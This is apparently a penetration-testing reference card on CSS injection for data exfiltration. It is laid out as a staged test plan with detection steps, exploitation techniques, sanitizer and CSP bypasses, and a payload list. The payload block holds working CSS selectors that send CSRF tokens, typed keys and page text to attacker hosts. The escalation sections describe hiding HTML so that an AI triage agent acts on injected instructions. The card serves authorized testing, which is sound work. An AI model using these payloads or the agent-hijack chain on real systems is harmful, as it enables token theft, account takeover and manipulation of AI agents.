# CSS Injection (XS-Leak / data exfiltration)

`pentesting-web/xs-search/css-injection/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/css-injection/README.md)

> Attacker-controlled CSS (or injected style/HTML) that the victim's browser evaluates lets an attacker exfiltrate secret DOM attribute values, text-node content, and other-user UI state, and can be weaponized into CSS-only clickjacking/keylogging inside trusted (e.g. webmail) UIs.

## Fire when you see (fingerprints)
- User input is reflected inside a <style> block, inline style= attribute, or compiled as LESS/SCSS
- App renders attacker HTML/CSS in a trusted context (webmail, support ticket, notification, profile, contenteditable composer)
- Page contains secret-bearing inputs/attributes: input[name=csrf], hidden CSRF tokens, authenticity_token, anti-CSRF value= attributes, href with ?token=
- Sanitizer allows url(), image-set(), @import, @font-face, custom properties (--var), or label[for]
- Ability to iframe the injectable page OR send multiple links to the victim (for CSS re-evaluation)
- No/weak CSP restricting img-src / font-src / style-src external resources


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* find a sink that reflects attacker CSS into a browser-evaluated context — input inside a `<style>` block, an inline `style=` attr, LESS/SCSS-compiled input, OR attacker HTML/CSS rendered in a trusted UI (product review, support-ticket message shown to staff, display-name/profile, news comment); inject `<style>*{color:red}</style>` or a bare attribute selector · *expect:* the style applies (visible restyle, or an attribute-selector `background:url()` fires) · *→* pass: P1 · fail: no attacker CSS reaches an evaluated context → class absent, stop.
- [P0.2] controlled A + B; proxy on; confirm you can frame the injectable page OR can send B multiple payload links (CSS re-evaluation prereq); baseline the rendered page + enumerate secret-bearing nodes with `document.querySelectorAll('input[id],button[id],select[id],textarea[id]')`.

**P1 · Surface mapping**
- [P1.1] CSS/HTML-evaluating sinks: review body, support-ticket message (renders in a separate staff/admin portal UI — a trusted, webmail-like context), profile/display-name, an SPA/Nuxt comment field, any email-template field.
- [P1.2] secret targets co-rendered on those pages: `input[name=csrf]`/`authenticity_token` hidden fields, `a[href^=…?token=]`, account email in `value=`/attributes.
- [P1.3] sanitizer capability probe — does it keep `url()`, `@import`, `@font-face`, `image-set()`, custom props `--var`, `label[for]`? Is any field compiled as LESS/SCSS (theme/skin)?

**P2 · Detection probes**
- [P2.1] *do:* attribute-selector external fetch — `input[name=x][value^="a"]{background:url(//COLLAB/a)}` (see Payloads) · *expect:* Collaborator hit at `/a` · *→* pass: P3 · fail: P2.3.
- [P2.2] *do:* if a contenteditable/rich composer exists, copy `<style>*{color:red}</style>` as HTML and paste · *expect:* brief red flash (CSS wins the sanitizer race) · *→* pass: P3 · fail: next.
- [P2.3] *do:* if the target input is `type=hidden` (no background fetch), retarget a visible following sibling via general-sibling `~` (see Payloads) · *expect:* sibling background fetch fires · *→* pass: P3 · fail: P2.4.
- [P2.4] *do:* diff raw stylesheet vs serialized CSSOM (keyframe names, mediaText) · *expect:* escaped bytes decode into `}`/`:`/declarations → sanitizer differential that escapes selector prefixing · *→* pass: P3 · fail: no CSS-injection primitive here.

**P3 · Confirmation**
- [P3.1] *do:* char-by-char oracle on YOUR OWN account's CSRF token — `value^="a"`, then `value^="ab"`… (see Payloads) · *expect:* Collaborator path confirms each true prefix char (baseline no-hit vs matched-prefix hit) · *→* pass: P4. floor: controlled own-account token, low volume — prove the mechanic on 1–2 chars and STOP (full brute = automated abuse, forbidden here).

**P4 · Exploitation ladder**
- [P4.1] recover a full short/enumerable own-account secret via `@import` recursive streaming (Pepe Vila) or inline `attr()+if()+image-set()` (see Payloads). *expect:* the controlled token reconstructs at Collaborator. floor: own token only; never iterate against a real user's page (stop-on-PII + no-automated-abuse).
- [P4.2] CSS-only clickjacking / `label[for]` activation in the trusted UI — overlay inherits a trusted click handler, or a retained `<label>` toggles a control whose id sits outside the untrusted subtree. *expect:* one benign UI action triggers. floor: benign action only, no destructive/state-changing click.

**P5 · Escalation & chaining**
- [P5.1] exfiltrated CSRF token → forge a state-changing request as the victim (chain to **csrf-cross-site-request-forgery**) → ATO; or leak a session/login token from an `href` → ATO. Pivot: token recovered in P4.1.
- [P5.2] CSS rendering disparity + indirect prompt injection — if the target's support triage uses an AI agent, the human sees benign `::before` text while the agent reads hidden HTML and acts (chain to llm-ai). Related: clickjacking, content-security-policy-csp-bypass, xs-search. Pivot: an AI reader is in the loop.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: injected payload + baseline (no-leak) vs payload (Collaborator hit) + the changed selector/prefix + before/after + raw req/resp + Collaborator log + screenshot/HAR. Run the 8-gate (did it cross a trust boundary? is the leaked value actually secret? reproducible?). Severity = demonstrated ceiling (CSRF-token exfil→ATO = High; UI-state leak only = Low/Med).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. "sanitizer strips `url()`+`@import`; CSP `font-src` blocks @font-face channel") + evidence ref to this card's `## Live results` and engagement memory; refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator renders the injected CSS and observes a stable 1-bit external-fetch oracle over ≥5 reps: an attribute-selector rule keyed to a KNOWN operator-planted own-account secret fires an outbound request to the operator collector ONLY when the guessed prefix matches (`value^="a"` hit vs `value^="z"` no-hit baseline). A benign restyle (`*{color:red}`) confirms the CSS-injection primitive but NOT exfil; the deterministic signal is the matched-prefix collector hit that distinguishes a secret state the validator itself set.
- **Success shapes:** attribute-selector `background:url()` prefix leak; general-sibling `~` retarget for `type=hidden` inputs; blind `:has()`/`:not()`; `@import` recursive streaming (Pepe Vila) and single-stylesheet overlapping-fragment `*=` presence oracle when repeated `@import` is blocked; inline `attr()+if()+image-set()` same-element read; error-based `@font-face`/`unicode-range`, `:target`+Scroll-to-Text-Fragment presence oracles; `label[for]` UI-activation and `option:checked` keylogger (CSS-only clickjacking/keylog). `*=` reports substring-present not position; `value$=` keyloggers fail on DOM-property typing (use styled `select`) — known limits, not negatives.
- **Benign proof (floor):** YOUR OWN account's planted token only; prove the mechanic on 1–2 prefix chars then STOP (full char-by-char brute = automated abuse, forbidden); never iterate against a real user's page (stop-on-PII); CSS-only click = one benign non-state-changing action.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: own-account UI-state / non-secret leak = Low/Medium; a recovered CSRF or session/login token → forged authed request → ATO = High. The CSS re-evaluation prerequisite (frameable page or multi-link delivery) is recorded as precondition.
- **Fallback:** clean deterministic oracle (matched-prefix collector hit vs no-hit baseline, ≥5-rep stable 1-bit oracle on a known own-account secret).

**Dedup:** per-input · key = each CSS/HTML-evaluating sink (route-template + the reflected field) that reaches a browser-evaluated style context — each needs its own output-encoding/sanitizer fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inject CSS that loads an external resource: input[name=x][value^="a"]{background:url(//attacker/a)} and watch for the callback
- Confirm you can frame the vulnerable page (needed to re-trigger CSS evaluation) or send many payload links
- For contenteditable composers: copy <style>*{color:red}</style> as HTML and paste; a brief red flash confirms CSS wins the race before sanitization
- Recon labelable targets with document.querySelectorAll('input[id],button[id],select[id],textarea[id]') to find label[for] clickjacking targets
- Check whether target input is type=hidden (no background fetch) -> need sibling ~ workaround
- Diff raw stylesheet against serialized CSSOM (keyframe names, mediaText) to find sanitizer differentials


## Exploitation
- Attribute-selector value brute force: input[name=csrf][value^="X"]{background-image:url(//attacker/X)} to leak prefix char-by-char
- Hidden-element bypass: target following siblings with general sibling combinator input[...]~*{background-image:url(...)}
- Blind attribute selector: combine :has() and :not() (html:has(input[name^="m"]):not(input[name="mytoken"])) to leak from unknown/blind pages
- @import recursive exfiltration (Pepe Vila): victim imports attacker stylesheet once; server streams successive @import + attribute-selector rounds leaking first+last char each round until whole secret recovered
- Single-stylesheet overlapping-fragment recovery: use *= substring presence oracle (href*="c2e") across many fragments at once, reconstruct token via de-Bruijn-style path joining when repeated @import is blocked
- Inline-style-only exfil: --val:attr(title); --steal:if(style(--val:"1"):url(/1);else:url(/2)); background:image-set(var(--steal)) -- reads same-element attr with no selectors/external sheet
- Error-based XS-Search: @font-face custom font fetched only if a cross-origin resource (favicon.ico in <object>) fails to load
- :target / Scroll-to-Text-Fragment oracle: :target::before{content:url(...)} with #:~:text=Administrator confirms presence of text on page
- @font-face unicode-range: external font fetched only when specific unicode chars present in the page text node
- Text-node ligature exfil: SVG font glyphs with huge horiz-adv-x + scrollbar background url() oracle detects char sequences by width change
- Charset leak with default fonts (no external assets): Comic Sans local font + unicode-range + animation widening div + scrollbar overflow oracle
- CSS-only clickjacking: fullscreen :before/:after with huge z-index inherits trusted element's click handler; chain overlays by z-index for multi-step actions
- Label-based UI activation: retained <label for="id"> activates labelable controls (ribbons, checkboxes, inputs) whose id is outside the untrusted subtree
- select-based keylogger: option+option:checked{background:url(?k=a)} detects typed option via :checked/:has()/adjacent-sibling; disguise with appearance:none;-webkit-text-security:disc


## Escalation
- Exfiltrate CSRF tokens -> forge authed state-changing requests as the victim
- Leak login/session tokens embedded in href attributes -> account takeover
- Chain CSS rendering disparity with indirect prompt injection: humans see benign :before/:after text while an AI agent reads hidden HTML and executes attacker steps
- CSS gadget: post-sanitization JS that appends data-* driven styles (position:fixed) + !important breaks out of the message pane into trusted UI
- Clipboard-race compact token recovery against 12-char hex login tokens inside longer attributes


## Bypasses
- Hidden input (no background): general sibling combinator ~ to style a visible following element
- Repeated @import blocked: single-stylesheet overlapping fragment (*=) method
- Image proxy / CSP allowlist bypass via parser differentials: calc(...)url(...), comments inside unquoted url(), escapes url(/\0a/evil), url(/\5c/...), unresolved custom-property fallbacks var(--x,'//attacker')
- if() equality requires double quotes for string literals (single quotes silently fail to match)
- CSSOM-serialization sanitizers: escaped bytes decode into } * : or full declarations during serialization, escaping selector prefixing
- Blocked outbound requests: digit-specific @font-face metrics to count chars then expose only matching link so victim's NEXT click exfiltrates


## Payloads
```
input[name="csrf"][value^="a"]{background-image:url(https://attacker.com/exfil/a)}
input[name="csrf"][value^="csrF"] ~ *{background-image:url(https://attacker.com/exfil/csrF)}
html:has(input[name^="m"]):not(input[name="mytoken"]){background:url(/m)}
@import url("//attacker.com:5001/start?");
a[href^="https://target/?token="]{&[href*="c2e16"]{background:url(//attacker/s/c2e16)}}
<div style='--val:attr(title);--steal:if(style(--val:"1"):url(/1);else:url(/2));background:image-set(var(--steal))' title=1>
:target::before{content:url(http://attacker/?Administrator)} ... #:~:text=Administrator
@font-face{font-family:poc;src:url(http://attacker/?A);unicode-range:U+0041}
<label for="RibbonModeToggle">Open UI</label>
option+option:checked{background:url(https://attacker/?k=a)}
background:image-set(var(--x,'//attacker.tld/open'));
content:url(/\5c/user.fm/uid.fastmail.com/track);
```


## Tools
- blind-css-exfiltration (hackvertor, github.com/hackvertor/blind-css-exfiltration)
- Pepe Vila @import PoC (gist cgvwzq/6260f0f0a47c009c87b4d46ce3808231)
- Burp AT skill (generates overlapping-fragment stylesheet + stitching script)
- InlineStyleAttributeStealer.bambda (Burp Custom Action for nested inline-style brute force)
- fontforge (build SVG ligature fonts -> woff)
- PortSwigger css-the-bomb-inside-your-inbox materials repo


## Notes
- Prerequisites: payload must allow long selectors; need CSS re-evaluation (frame the page or many links); external resources may be CSP-restricted
- Presence oracle (*=) reports substring occurs somewhere, NOT position or occurrence count
- input[value$=...] keyloggers usually fail because typing changes the DOM property not the HTML attribute - use styled select instead
- Scroll-to-Text-Fragment is constrained: matches words/sentences only, top-level browsing context only, requires user-activation gesture
- Inline-style attr()+if()+image-set() works on Chromium at time of research; best for finite/enumerable value spaces (IDs, flags, short usernames)
- LESS @import (inline) makes compiler fetch and embed a resource -> CSS-injection + XS-Leak primitive when attacker input compiled as LESS


## Related
- xs-search (XS-Leaks)
- clickjacking
- content-security-policy-csp-bypass
- HTML injection
- AI/AI-Prompts (indirect prompt injection)
- less-code-injection
